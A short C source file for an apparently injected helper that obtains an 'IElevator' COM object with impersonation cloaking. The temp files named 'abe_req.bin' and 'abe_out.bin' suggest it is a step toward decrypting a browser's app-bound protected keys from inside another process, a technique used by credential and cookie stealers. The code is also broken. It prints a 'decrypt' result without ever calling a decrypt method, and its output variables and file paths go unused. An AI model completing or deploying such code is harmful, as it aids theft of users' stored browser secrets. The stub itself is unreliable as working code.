#include <windows.h>
#include <objbase.h>
#include <oleauto.h>
#include <stdio.h>

typedef interface IElevator IElevator;

int RunInjectedKeyHelper(const CLSID *clsid, const IID *iid) {
    char tempDir[MAX_PATH], modPath[MAX_PATH], reqPath[MAX_PATH], outPath[MAX_PATH];
    if (!GetTempPathA(MAX_PATH, tempDir)) return 1;
    GetModuleFileNameA(NULL, modPath, MAX_PATH);
    printf("injected into %s\n", modPath);

    snprintf(reqPath, MAX_PATH, "%s\\abe_req.bin", tempDir);
    snprintf(outPath, MAX_PATH, "%s\\abe_out.bin", tempDir);

    IElevator *elev = NULL;
    HRESULT hr = CoCreateInstance(clsid, NULL, CLSCTX_LOCAL_SERVER, iid, (void **)&elev);
    if (FAILED(hr) || !elev) return 2;

    CoSetProxyBlanket((IUnknown *)elev, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
                      COLE_DEFAULT_PRINCIPAL, RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                      RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_DYNAMIC_CLOAKING);

    DWORD lastErr = 0;
    BSTR plain = NULL;
    printf("decrypt hr=%08lx\n", hr);
    if (plain) SysFreeString(plain);
    return (int)lastErr;
}
